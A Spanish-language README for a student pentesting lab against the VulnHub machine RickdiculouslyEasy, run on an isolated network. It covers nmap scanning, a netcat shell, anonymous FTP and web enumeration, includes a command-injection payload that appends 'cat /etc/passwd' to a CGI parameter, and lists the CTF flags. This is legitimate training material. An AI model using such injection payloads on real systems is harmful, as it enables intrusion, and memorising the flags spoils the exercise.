# Laboratorio RickdiculouslyEasy

Pentesting guiado sobre la máquina vulnerable **RickdiculouslyEasy: 1** (VulnHub), ejecutado en un
laboratorio aislado con **Kali Linux** como atacante. El objetivo es reconocer servicios, explotar
configuraciones débiles y recolectar las banderas (flags) del CTF.

> **Uso autorizado únicamente.** Todas las pruebas se realizan en una red aislada y sobre una
> máquina de práctica propia. No apliques estas técnicas sobre sistemas que no te pertenezcan o
> para los que no tengas permiso explícito.

**Autores:** Ruben Dario Moreno Rivera · Joham Eliasid Osorio Quintero — UTS, Bucaramanga (2026)

---

## Entorno del laboratorio

| Elemento | Detalle |
|---|---|
| Hipervisor y red | Oracle VirtualBox — Red aislada **Solo-anfitrión** (Host-Only Adapter) |
| Máquina atacante | Kali Linux — Adaptador 1: NAT · Adaptador 2: Solo-anfitrión |
| Máquina objetivo | RickdiculouslyEasy: 1 (Fedora 26 Server) — Adaptador 1: Solo-anfitrión |
| Subred | `192.168.56.0/24` |
| IP del objetivo | `192.168.56.103` |

## Requisitos previos

- Oracle VirtualBox con un adaptador **Host-Only** (`192.168.56.0/24`).
- Máquina Kali Linux conectada a esa misma red aislada.
- OVA de [RickdiculouslyEasy: 1](https://www.vulnhub.com/entry/rickdiculouslyeasy-1,207/) importada en VirtualBox.
- Herramientas en Kali: `nmap`, `netcat (nc)`, `ftp`, `curl`, `gobuster`, `nikto`, `ssh`.
- *(Recomendado)* Crear un **Snapshot** de la VM objetivo antes de empezar.

---

## Procedimiento

### Paso 1 — Verificar la red aislada y la conectividad
```bash
ip a
ping -c 3 192.168.56.103
```
Confirma las interfaces de Kali y que hay respuesta ICMP (0% packet loss) desde el objetivo.

### Paso 2 — Escaneo completo de puertos y servicios (Bandera 1)
```bash
sudo nmap -n -sV -p- 192.168.56.103 -oN escaneo_inicial.txt
```
Puertos abiertos confirmados:

| Puerto | Servicio | Observación |
|---|---|---|
| 21/tcp | vsftpd 3.0.3 (FTP) | Acceso anónimo → Paso 4 |
| 22/tcp | SSH (banner falso) | Señuelo (banner simulado de Ubuntu 14.04) |
| 80/tcp | Apache httpd 2.4.27 | Servidor web → Paso 5 |
| 9090/tcp | Cockpit web service | Consola de Fedora → Paso 10 |
| 13337/tcp | Servicio personalizado | **Bandera 1** expuesta en el banner |
| 22222/tcp | OpenSSH 7.5 | SSH real en puerto no estándar → Paso 11 |
| 60000/tcp | Servicio personalizado | Shell interactiva → Paso 3 |

> **Bandera 1:** `FLAG:{TheyFoundMyBackDoorMorty}-10Points` (visible en el banner del puerto 13337).

### Paso 3 — Shell en el puerto 60000 con Netcat (Bandera 2)
```bash
nc 192.168.56.103 60000
ls
cat FLAG.txt
id && pwd
```
> **Bandera 2:** `FLAG{Flip the pickle Morty!} - 10 Points` (ruta `/root/blackhole/`).

### Paso 4 — Acceso anónimo al FTP, puerto 21 (Bandera 3)
```bash
ftp 192.168.56.103
# Usuario: anonymous   Contraseña: (Enter)
ls -la
get FLAG.txt
bye
cat FLAG.txt
```
> **Bandera 3:** contenida en el `FLAG.txt` descargado por FTP anónimo.

### Paso 5 — Reconocimiento del servidor web (puerto 80)
```bash
curl -s http://192.168.56.103/robots.txt
```
Revela rutas: `/cgi-bin/root_shell.cgi`, `/cgi-bin/tracertool.cgi`, `/cgi-bin/*`.

### Paso 6 — Organizar y subir evidencias a Git
```bash
mkdir -p ~/taller-vulnhub/capturas ~/taller-vulnhub/salidas
mv ~/escaneo_inicial.txt ~/taller-vulnhub/salidas/
cd ~/taller-vulnhub
git init
git add .
git commit -m "docs: evidencias laboratorio RickdiculouslyEasy"
git branch -M main
git remote add origin https://github.com/TU_USUARIO/TU_REPOSITORIO.git
git push -u origin main
```
Capturas recomendadas: red Host-Only, Snapshots, salida de `ping`/`nmap`, banderas de Netcat y FTP.

### Paso 7 — tracertool.cgi (posible inyección de comandos)
```bash
curl -s http://192.168.56.103/cgi-bin/tracertool.cgi | less
curl -s "http://192.168.56.103/cgi-bin/tracertool.cgi?ip=127.0.0.1;cat+/etc/passwd"
```
Si la entrada no se sanitiza, el `;` permite encadenar comandos (RCE). Ajusta el nombre del
parámetro al que aparezca en el HTML real.

### Paso 8 — Explorar root_shell.cgi
```bash
curl -s http://192.168.56.103/cgi-bin/root_shell.cgi
```
Documenta la respuesta exacta antes de asumir que entrega una shell.

### Paso 9 — Enumeración web más profunda
```bash
gobuster dir -u http://192.168.56.103 -w /usr/share/wordlists/dirb/common.txt -x txt,php,cgi
nikto -h http://192.168.56.103
```

### Paso 10 — Revisar Cockpit (puerto 9090)
```bash
curl -sk https://192.168.56.103:9090
```
Consola de administración de Fedora; exige credenciales.

### Paso 11 — Acceso por SSH (puerto 22222)
```bash
ssh -p 22222 usuario@192.168.56.103
```
Solo tiene sentido con credenciales o clave obtenidas en pasos anteriores. **No inventar credenciales.**

---

## Resumen de banderas

| # | Vector | Bandera | Puntos |
|---|---|---|---|
| 1 | Banner del puerto 13337 | `FLAG:{TheyFoundMyBackDoorMorty}` | 10 |
| 2 | Shell del puerto 60000 (Netcat) | `FLAG{Flip the pickle Morty!}` | 10 |
| 3 | FTP anónimo (puerto 21) | `FLAG.txt` descargado | 10 |

---

## Contenido del repositorio

| Archivo | Descripción |
|---|---|
| `Laboratorio_RickdiculouslyEasy.pdf` / `.docx` | Informe completo del laboratorio |
| `presentacion_Pentesting_RickdiculouslyEasy.pdf` / `.pptx` | Presentación del trabajo |
| `Video_RickdiculouslyEasy.mp4` | Video demostrativo |
| `Rickdiculously Easy/` | Máquina virtual (excluida del repositorio vía `.gitignore`) |

> La carpeta `Rickdiculously Easy/` contiene los discos de la VM y está ignorada por Git por su tamaño.
